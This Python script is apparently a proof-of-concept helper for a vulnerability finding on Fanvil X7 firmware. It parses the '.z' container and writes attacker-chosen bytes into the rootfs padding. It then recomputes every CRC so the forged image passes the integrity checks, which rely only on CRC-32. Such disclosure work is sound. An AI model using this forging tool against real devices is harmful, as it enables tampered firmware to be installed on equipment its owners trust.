#!/usr/bin/env python3
"""Fanvil X7 '.z' firmware container: parse, verify and restamp (PoC helper for B10-17).

Container (all multi-byte header fields big-endian):
  0x00  0x60-byte Fanvil wrapper, product id (ASCII) at 0x3c      (only consumed when the CGI request
                                                                 carries name=not_match)
  0x60  TypeHdr: u32 magic 0x7d9f8001, u32 type, u32 crc          crc = crc32_noinv(ntoh magic||type)
  0x6c  AppHdr (0x94 bytes): u32 kernel crc, u32 kernel size, u32 rootfs crc, u32 rootfs size,
        0x14..0x8f date / image name (raw bytes), u32 header crc at +0x90
        header crc = crc32_noinv(ntoh(first 16 bytes) || raw[0x10:0x90])   (libota ota_CrcAppHdr)
  0x100 kernel payload, then rootfs payload (UBI image)
crc32_noinv(b) = zlib.crc32(b) ^ 0xffffffff   (libota bcm_crc32_noinv, init 0xffffffff)

usage:
  zforge.py info   <image.z>
  zforge.py forge  <vendor.z> <out.z> --mark TEXT      write TEXT into the 0xFF padding at the end of
                                                       the rootfs payload and restamp every CRC
  zforge.py inner  <in.z> <out.z>                      strip the 0x60 wrapper (TypeHdr first)
  zforge.py restamp <in.z> <out.z>                     recompute all three header CRCs
No key, secret or vendor tooling is involved: everything is CRC-32.
"""
import argparse, struct, sys, zlib

WRAP = 0x60
noinv = lambda b: zlib.crc32(b) ^ 0xffffffff
be = lambda v: struct.pack('>I', v)


def base(img):
    """Offset of the TypeHdr: 0x60 behind the Fanvil wrapper, or 0 for the stripped inner image."""
    return WRAP if img[WRAP:WRAP + 4] == b'\x7d\x9f\x80\x01' else 0


def fields(img):
    b = base(img)
    tmagic, ttype, tcrc = struct.unpack('>III', img[b:b + 12])
    kcrc, ksize, fcrc, fsize = struct.unpack('>IIII', img[b + 12:b + 28])
    hcrc = struct.unpack('>I', img[b + 12 + 0x90:b + 12 + 0x94])[0]
    return dict(tmagic=tmagic, ttype=ttype, tcrc=tcrc, kcrc=kcrc, ksize=ksize, fcrc=fcrc, fsize=fsize, hcrc=hcrc)


def type_crc(img):
    b = base(img)
    return noinv(struct.pack('<II', *struct.unpack('>II', img[b:b + 8])))


def app_crc(img):
    b = base(img)
    h = img[b + 12:b + 12 + 0x94]
    conv = b''.join(struct.pack('<I', struct.unpack('>I', h[i:i + 4])[0]) for i in (0, 4, 8, 12)) + h[0x10:0x90]
    return noinv(conv)


def payload_crcs(img):
    f = fields(img)
    p = base(img) + 0xa0
    k = img[p:p + f['ksize']]
    r = img[p + f['ksize']:p + f['ksize'] + f['fsize']]
    return noinv(k), noinv(r), len(r)


def info(img):
    f = fields(img)
    t, a, (k, r, rlen) = type_crc(img), app_crc(img), payload_crcs(img)
    print('size %d  %s  TypeHdr magic=0x%08x type=%d' % (
        len(img), 'wrapper pid=%r' % img[0x3c:0x40] if base(img) else 'inner image (no wrapper, no PID)',
        f['tmagic'], f['ttype']))
    print('kernel: size=0x%x crc=0x%08x  rootfs: size=0x%x crc=0x%08x  AppHdr crc=0x%08x' % (
        f['ksize'], f['kcrc'], f['fsize'], f['fcrc'], f['hcrc']))
    print('TypeHdr crc  stored 0x%08x computed 0x%08x  %s' % (f['tcrc'], t, 'OK' if f['tcrc'] == t else 'BAD'))
    print('AppHdr  crc  stored 0x%08x computed 0x%08x  %s' % (f['hcrc'], a, 'OK' if f['hcrc'] == a else 'BAD'))
    print('kernel  crc  stored 0x%08x computed 0x%08x  %s' % (f['kcrc'], k, 'OK' if f['kcrc'] == k else 'BAD'))
    print('rootfs  crc  stored 0x%08x computed 0x%08x  %s' % (f['fcrc'], r, 'OK' if f['fcrc'] == r else 'BAD'))
    print('payload bytes available: %d (need %d)' % (len(img) - base(img) - 0xa0, f['ksize'] + f['fsize']))
    return f['tcrc'] == t and f['hcrc'] == a and f['kcrc'] == k and f['fcrc'] == r


def restamp(img):
    img = bytearray(img)
    f = fields(img)
    b, p = base(img), base(img) + 0xa0
    kcrc = noinv(bytes(img[p:p + f['ksize']]))
    fcrc = noinv(bytes(img[p + f['ksize']:p + f['ksize'] + f['fsize']]))
    img[b + 12:b + 16] = be(kcrc)          # payload CRCs first: they are covered by the header CRC
    img[b + 20:b + 24] = be(fcrc)
    img[b + 12 + 0x90:b + 12 + 0x94] = be(app_crc(img))   # header CRC last
    img[b + 8:b + 12] = be(type_crc(img))
    return bytes(img)


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest='cmd', required=True)
    p = sub.add_parser('info'); p.add_argument('image')
    p = sub.add_parser('forge'); p.add_argument('vendor'); p.add_argument('out'); p.add_argument('--mark', default='B10-17 FORGED FIRMWARE')
    p = sub.add_parser('inner'); p.add_argument('image'); p.add_argument('out')
    p = sub.add_parser('restamp'); p.add_argument('image'); p.add_argument('out')
    a = ap.parse_args()
    if a.cmd == 'info':
        sys.exit(0 if info(open(a.image, 'rb').read()) else 1)
    if a.cmd == 'inner':
        img = open(a.image, 'rb').read()
        assert base(img) == WRAP, 'image has no Fanvil wrapper'
        open(a.out, 'wb').write(img[WRAP:]); info(img[WRAP:]); return
    if a.cmd == 'restamp':
        img = open(a.image, 'rb').read(); open(a.out, 'wb').write(restamp(img)); info(restamp(img)); return
    img = bytearray(open(a.vendor, 'rb').read())
    f = fields(img)
    assert restamp(img) == bytes(img), 'vendor image does not round-trip: refusing to forge'
    tail = img[base(img) + 0xa0 + f['ksize'] + f['fsize'] - 0x20000:]
    pad = len(tail) - len(tail.rstrip(b'\xff'))
    assert pad >= 64, 'no 0xFF padding at the end of the rootfs payload'
    off = len(img) - pad                      # first padding byte of the last erase block
    mark = a.mark.encode()
    img[off:off + len(mark)] = mark           # attacker-controlled bytes inside the rootfs payload
    out = restamp(bytes(img))
    open(a.out, 'wb').write(out)
    print('rootfs payload: last %d bytes are unused 0xFF padding, marker %r written at 0x%x' % (pad, mark, off))
    info(out)


if __name__ == '__main__':
    main()
